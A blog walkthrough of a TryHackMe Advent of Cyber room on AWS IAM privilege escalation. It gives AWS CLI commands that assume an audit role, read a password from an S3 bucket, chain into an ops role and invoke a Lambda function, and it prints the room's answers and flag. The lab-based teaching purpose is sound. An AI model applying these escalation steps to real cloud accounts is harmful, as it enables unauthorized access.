---
title: "TryHackMe IAM Home Alone: AWS IAM Privilege Escalation"
date: 2026-12-23T22:58:00+05:30
lastmod: 2026-12-23T22:58:00+05:30
author: Animesh Roy
avatar: /img/avatar.jpeg
authorlink: https://anir0y.in
featureimage: img/thm-iamhome/00-thumbnail.png

categories:
  - TryHackMe
tags:
  - tryhackme
  - thm
  - rooms
  - Advent of Cyber
  - AWS
  - IAM
  - privilege escalation
  - cloud security
  - sts:AssumeRole
  - Lambda

draft: false
description: "TryHackMe IAM Home Alone walkthrough: enumerate AWS IAM users, assume a role, loot an S3 vault, and chain the ops role for privilege escalation to the flag."
---

| <script src="https://tryhackme.com/badge/434937"></script>| <a class="twitter-follow-button" href="https://twitter.com/anir0y" data-size="large"> Follow @anir0y<a>|
|---|---|
|IAM Home Alone |![IAM Home Alone room icon](https://cdn-images.tryhackme.com/room-icons/68baea2454c82afe90fd7020-1795449148917)|

IAM Home Alone is Day 23 of TryHackMe Advent of Cyber 2026, and it swaps the usual Linux box for a live AWS account. Techo has locked McSkidy and Echo out of the Power Plant controls, but one forgotten temporary IAM user is still valid, and that single thread is enough to pull the whole account apart. The room walks the classic cloud escalation story: a near-useless identity, one `sts:AssumeRole` grant, an S3 bucket that should never have been readable, and a Lambda function that hands you the keys.

This is a cloud console lab, not a box. There is no AttackBox, no VM, and no target IP. You click **Cloud Details**, generate the AWS environment, and log in to the AWS Console with the credentials from the **Credentials** tab. If you want the other side of this year's AWS content, the Day 22 room [Booby-Trapped Invite](/post/thm-room-boobytrapped-invite/) covers an AI-agent attack, and [IDOR](/post/thm-room-idor-aoc2026/) is the closest "one weak permission unlocks everything" sibling on the web side.

Everything below was done in `us-east-1`. The lab hands you throwaway credentials that expire in an hour, so I have left the lab account ID visible but kept the password and secret key out of every screenshot.

## Task 1: Introduction

The intro is the setup. Open **Cloud Details**, click **Generate Environment**, wait for the state to flip to **Ready** (about a minute), then switch to the **Credentials** tab and use **Go to AWS Console**. The IAM user sign-in form pre-fills the account ID; the username is the same 12-digit account number, and the password comes from the same tab. Confirm you land in `us-east-1`. There is no answer to submit, so mark the task complete and move on.

## Task 2: Enumeration

Before touching anything, look around. In the console, search for **IAM**, open the service, and click **IAM users** in the left menu.

![IAM users list showing six users in the account](/img/thm-iamhome/01-iam-users.png)

The account has six users: `000000000000`, `11111111111`, the temp account you are logged in as (`713881809787`, the 12-digit one), `echo`, `mcskidy`, and `techo`. Your account, McSkidy's, and Echo's all have no policy attached and no group, which is exactly why the story says everyone is locked out. The answer to **how many IAM users are there in total** is **6**.

The same count drops out of the CLI if you prefer CloudShell:

```bash
  # count every user in the account
aws iam list-users --query 'length(Users)'
```

## Task 3: Finding A Way

A user with no policy is a dead end, so the only useful thing is the one identity that does have a policy: the temp account. Open the temp user, go to the **Permissions** tab, and expand the attached **TempUserPolicy**. Most of it is read-only IAM enumeration, but one statement matters.

![TempUserPolicy showing an sts:AssumeRole grant scoped to PowerPlantAuditRole](/img/thm-iamhome/02-assume-role.png)

```json
{
    "Action": [ "sts:AssumeRole" ],
    "Resource": "arn:aws:iam::713881809787:role/PowerPlantAuditRole",
    "Effect": "Allow",
    "Sid": "AssumeRoleA"
}
```

The policy allows exactly one real action: assume a single role, scoped by ARN. The name of the first role is **PowerPlantAuditRole**. A role is a different kind of identity from a user. It has permissions but no password; you do not log in as it, you *become* it, and only if its trust policy already trusts you. Checking that role's **Trust relationships** tab confirms the temp user is the trusted principal, which is what makes the next step work.

{{< ad >}}

## Task 4: Escalation

Now actually become the role. The console way is the account menu in the top-right, **Switch Role**, then fill in your account ID and `PowerPlantAuditRole`. The room also documents an "Advanced" CloudShell path, which is faster and leaves a cleaner trail, so that is what I used. From CloudShell, assume the role and export the temporary credentials:

```bash
ACCT=713881809787
eval $(aws sts assume-role \
  --role-arn arn:aws:iam::$ACCT:role/PowerPlantAuditRole \
  --role-session-name audit \
  --query 'Credentials.[AccessKeyId,SecretAccessKey,SessionToken]' \
  --output text | awk '{print "export AWS_ACCESS_KEY_ID="$1" AWS_SECRET_ACCESS_KEY="$2" AWS_SESSION_TOKEN="$3}')
aws sts get-caller-identity
  # Arn: arn:aws:sts::713881809787:assumed-role/PowerPlantAuditRole/audit
```

The audit role can read S3, so list the bucket and dump the two interesting objects:

```bash
aws s3 ls
  # wareville-powerplant-vault-713881809787
aws s3 cp s3://wareville-powerplant-vault-713881809787/password.txt -
  # TechoWasHere99
aws s3 cp s3://wareville-powerplant-vault-713881809787/ops-access.txt -
  # Ops role for PowerPlant systems: PowerPlantOpsRole
  # Assume it if you actually need to touch the controls.
```

![CloudShell output showing the S3 vault reads, the ops role, and the unlocked flag](/img/thm-iamhome/03-escalation.png)

The access code inside the vault is **TechoWasHere99**, straight out of `password.txt`. The `ops-access.txt` note names the second role, **PowerPlantOpsRole**, and tells you it is the identity that can actually drive the controls. Check that role's permissions the same way and you will see it can invoke Lambda, which is the whole point of hopping to it.

## Task 5: Unlock

The ops role trusts the audit role, so you can chain directly from the credentials you already have (role chaining) rather than switching all the way back to the base user:

```bash
eval $(aws sts assume-role \
  --role-arn arn:aws:iam::$ACCT:role/PowerPlantOpsRole \
  --role-session-name ops \
  --query 'Credentials.[AccessKeyId,SecretAccessKey,SessionToken]' \
  --output text | awk '{print "export AWS_ACCESS_KEY_ID="$1" AWS_SECRET_ACCESS_KEY="$2" AWS_SESSION_TOKEN="$3}')
```

Now find the control function. In the console this is Lambda, the **PowerPlantUnlock** function, **Test**, clear the payload between the braces, and **Invoke**. An empty password returns `ACCESS DENIED`. Feed it the code from the vault and the plant unlocks. From the CLI:

```bash
aws lambda invoke --function-name PowerPlantUnlock \
  --payload '{"password":"TechoWasHere99"}' \
  --cli-binary-format raw-in-base64-out resp.json >/dev/null
python3 -m json.tool resp.json
```

```json
{
    "status": "ACCESS GRANTED",
    "components": [
        "Reactor Core - UNLOCKED",
        "Cooling System - UNLOCKED",
        "Turbine Control - UNLOCKED",
        "Main Gate - UNLOCKED",
        "Security Doors - UNLOCKED"
    ],
    "flag": "THM{th3_f1n4l_sh0wd0wn}"
}
```

The flag returned once the Power Plant is unlocked is **THM{th3_f1n4l_sh0wd0wn}**.

## Task 6: Epilogue

The epilogue is a wrap-up with no answer. The plant is back under control, Techo is locked out of his own lockout, and the room closes. Mark it complete to hit 100 percent.

![TryHackMe room complete page for IAM Home Alone](/img/thm-iamhome/04-complete.png)

## Takeaways

Two things worth carrying out of this room:

- **One scoped `sts:AssumeRole` is a full escalation primitive.** The temp user could do almost nothing on its own, but a single Allow on one role name, plus a trust policy that named that user, was enough to reach S3, read looted credentials, and chain into a second role with Lambda rights. In a real account the same shape shows up as an over-trusting trust policy or a wildcard `Resource` on `sts:AssumeRole`; audit both, and treat any readable bucket full of `*-access.txt` notes as a finding on its own.
- **Role chaining skips the base identity.** The ops role trusted the audit role, not just the user, so I never had to switch back and forth; I assumed audit, then assumed ops from inside that session. Attackers love this because each hop can drop a different session name and blur who started the chain, which is exactly why CloudTrail correlation on `AssumeRole` events matters.

Room solved 100%: 6 tasks, 5 answers.
